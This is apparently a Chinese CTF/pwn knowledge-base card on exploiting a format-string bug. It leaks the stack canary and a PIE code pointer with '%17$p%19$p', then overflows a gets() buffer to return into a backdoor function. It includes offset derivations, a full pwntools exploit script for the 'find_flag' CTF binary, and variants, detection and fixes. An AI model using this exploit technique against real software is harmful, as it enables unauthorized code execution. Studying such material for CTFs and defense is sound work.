---
id: binary-pwn-format-string-canary-pie-leak-ret2text-backdoor
title: 格式化字符串一次泄露 Canary 与 PIE 代码指针，二次栈溢出 ret2text 后门
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-canary-pie-leak-ret2text
aliases:
- 格式化字符串泄露 canary 和 PIE
- '%17$p Canary'
- '%19$p PIE'
- printf(format) 泄露代码基址
- canary PIE 双泄露
- PIE 基址计算 ret2text
- 格式化字符串绕过 canary 与 PIE
tags:
- pwn
- format-string
- canary
- pie
- stack-overflow
- ret2text
- aslr
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V704
  verified_at: '2026-11-13T22:27:11+08:00'
  notes: 已对照原文与图01-03核对：checksec Full RELRO/Canary/NX/PIE；IDA 为 printf(format)+strcat(format,"!\n")+printf(format) 后 gets(v2[56])；gdb 栈 format 首参 0x7fffffffddd0、canary 0x...de28（差 0x58=11 槽+6=%17）、mov eax,0 0x...de38（差 0x68=13 槽+6=%19），与原文偏移计算和 %17$p/%19$p 一致；后门 0x1228 与 mov eax,0 0x146f 差值 0x247、溢出布局 0x38 填充+canary+8+RIP 均与 exp 一致。修正 PoC 注释：%p 不补零，原文 recv(18)/recv(14) 的固定宽度仅对特定泄露值成立，已在 staging 与 knowledge 注明并指向变体的分隔符/零填充方案。dedup top 候选（puts 越界泄 PIE）为不同漏洞原语，保留。原文未显式标注受影响版本，未设置。未复现。
---

## 一句话结论

当同一函数里先 `printf(用户输入)`（格式串可控）、后又把超长输入读入栈缓冲区（二次栈溢出），且二进制同时开启 Canary 与 PIE 时，可用一次 `%N$p%M$p` 同时读出栈上的 Canary 和指向代码段的返回/代码指针；用后者减去 IDA 中对应指令的静态偏移得到 PIE 基址，再由基址加后门函数偏移算出绝对地址，第二次溢出回填 Canary 并把返回地址改成后门地址，即可 ret2text 拿 flag。

## 原理

- **格式化字符串的位置参数**：x86-64 SysV 下 `printf` 的前若干个可变参数使用寄存器（format 本身在 RDI，随后 RSI、RDX、RCX、R8、R9），更靠后的参数按顺序从栈上取；`%N$p` 直接读取第 N 个参数槽并以十六进制打印。格式串缓冲区本身就在栈上，所以它后面固定间距处的 Canary、保存的返回地址、栈上残留的代码指针都有固定的参数索引。
- **Canary 槽位计算**：Canary 是 `fs:0x28` 处的栈保护值，低字节固定为 `0x00`。本例 gdb 中格式串首参数在 `0x7fffffffddd0`，Canary 在 `0x7fffffffde28`，差 `0x58 = 88 = 11*8` 个槽；再加上 6 个寄存器参数，得到 `%17$p`。泄露值形如 `0x……00` 且每次进程启动都变化，必须本次泄露、本次回填——函数 epilogue 用 `__readfsqword(0x28) ^ v3` 校验，回填错误直接 `__stack_chk_fail`。
- **PIE 基址计算**：PIE 只随机化模块加载基址，不改变指令在 ELF 内的静态偏移，因此栈上保存的代码指针（返回地址或函数内指令地址）低 12 位相对模块固定。本例 `0x7fffffffde38` 处保存的是 main 中 `mov eax, 0`（IDA 静态偏移 `0x146f`）的运行时地址，距格式串首参数 `0x68 = 13*8` 个槽，加 6 个寄存器参数得 `%19$p`；泄露值减去 `0x146f` 即 PIE 基址。后门函数静态偏移 `0x1228`，因此 `backdoor = leak - 0x146f + 0x1228 = leak - 0x247`。
- **二次溢出布局**：第二个 `gets(v2)` 写入 56 字节缓冲区，溢出后布局为「`0x40-8` 字节填充 → Canary（8 字节）→ 保存的 RBP（8 字节）→ 返回地址」；`gets` 自动追加 NUL，长度足够覆盖返回地址。Canary 正确后函数正常返回到被改写的返回地址。
- **为什么必须泄露**：ASLR 下 PIE 基址每次运行不同、Canary 每次运行不同；不泄露就无法同时构造出能通过校验且落到后门的 payload。一次 `printf` 的两个 `%N$p` 连写，printf 顺序解析两个位置参数，一次交互即可拿到两个值。

## 触发条件

- 程序把用户输入直接交给 `printf` 作为格式串（`printf(buf)`），且该缓冲区在栈上、长度足以容纳 `%N$p%M$p`。
- 同一函数/进程存在第二次可控的栈溢出，且该函数带 Canary 校验。
- 二进制开启 PIE + Canary（NX 不阻止 ret2text，Full RELRO 也不影响栈上返回地址覆写）。
- 二进制内存在可直接完成目标的后门函数（读 flag / 起 shell），其静态偏移已知。
- 栈上泄露槽位在同一二进制、同一编译环境下稳定；可通过 gdb 断在 `printf` 调用点确认。

## 利用步骤

1. `checksec` 确认 Canary、PIE、NX；IDA 反编译定位 `printf(buf)` 与二次 `gets(v2)`，记录用于泄露的指令（如 `mov eax, 0`，偏移 `0x146f`）与后门函数偏移（如 `0x1228`）。
2. gdb 断在 `printf`，输入一串 `%p`，用 `stack 60` 对比栈上 Canary（形如 `0x……00`）和代码指针相对格式串首参数的字节差；参数索引 = 差值 / 8 + 6（6 个寄存器参数）。
3. 发送 `%17$p%19$p`（索引按目标样本重算），`recvuntil` 固定前缀后按输出宽度解析 Canary 与代码指针；`pie_base = code_leak - 0x146f`，`backdoor = pie_base + 0x1228`。
4. 第二次输入发送 `b'a'*(0x40-8) + p64(canary) + b'a'*8 + p64(backdoor)`。
5. 函数返回跳到后门，后门打印 flag 或起 shell。

## PoC

原文 exp（偏移对应 [深育杯 2021] find_flag 样本，换题需重新计算）：

```python
from pwn import *
context.log_level = 'debug'
io = process('./find_flag')

payload = '%17$p' + '%19$p'
io.sendlineafter('name? ', payload)
io.recvuntil('Nice to meet you, ')
canary = int(io.recv(18), 16)        # 原文按 "0x"+16 hex 取 18 字节；%p 不补零，宽度随高位变化，见变体
addr = int(io.recv(14), 16)          # 原文取 14 字节；PIE 指针高位为 0 时更短，建议改用分隔符/零填充

main = 0x146f                        # mov eax, 0 的静态偏移
shell = 0x1228                       # 后门函数静态偏移
shelladr = addr - (main - shell)     # = addr - 0x247

io.recvuntil('Anything else? ')
payload = b'a' * (0x40 - 8) + p64(canary) + b'a' * 8 + p64(shelladr)
io.sendline(payload)
io.interactive()
```

```text
预期：第一次 printf 输出 "<canary><code_addr>"，
第二次溢出后函数返回跳转到 backdoor，输出 flag。
```

## 变体与关联

- **变体（libc 方向）**：第二个泄露槽若指向 libc（如 `__libc_start_call_main+X`），可改为泄露 libc 基址后走 ret2libc/one_gadget；与 [[binary-pwn-format-string-canary-libc-leak-rop-system]] 同型，只是把第二个 leak 从 libc 换成 PIE 代码指针。
- **变体（固定宽度解析）**：用 `%17$p|%19$p` 加分隔符，或用 `%17$016lx` 零填充到固定宽度，避免泄露值高位为 0 时 `recv(18)` 错位。
- **变体（写入路径）**：无后门时改用 `%n` 系列把 GOT/返回地址写成目标地址（参见本目录 GOT 覆写与 %hhn 系列卡），或泄露 libc 后写 `__free_hook`/返回地址。
- **关联**：[[binary-pwn-format-string-canary-leak-ret2copy-authorized-keys]]（同型：canary 泄露 + 溢出返回到二进制内函数；该卡为 No PIE + copy_file 写 authorized_keys，本卡为 PIE + 后门 ret2text，触发条件与 PoC 不同）、[[binary-pwn-format-string-canary-libc-leak-rop-system]]（canary+libc 双泄露）、[[binary-pwn-format-string-full-protect-hhn-reenter-rop-staging]]（全保护下同样用 `%19$p` 泄 PIE）。
- **边界**：格式串被过滤 `%`/`$`/长度受限时不成立；泄露槽位不稳定（不同编译/优化等级改变栈布局）需重新用 gdb 定位；PIE 关闭时直接用固定后门地址即可，无需第二步泄露。

## 检测与防御

- **检测**：输入中出现 `%17$p`、`%19$p` 等参数化格式串；进程触发 `__stack_chk_fail` 崩溃；代码审计搜索 `printf(user_input)`、`fprintf`、`syslog` 的格式串误用。
- **修复**：所有输出改为 `printf("%s", buf)`；`gets` 改 `fgets` 并做长度边界校验；编译加 `-Wformat-security -Werror=format-security`。
- **加固**：Canary/PIE 只能提高利用门槛，不能修复格式串漏洞；移除生产二进制中的后门函数；上传/服务程序对输入长度与 `%` 字符做限制仅作补充；Full RELRO 保护 GOT 但防不住栈上返回地址改写。
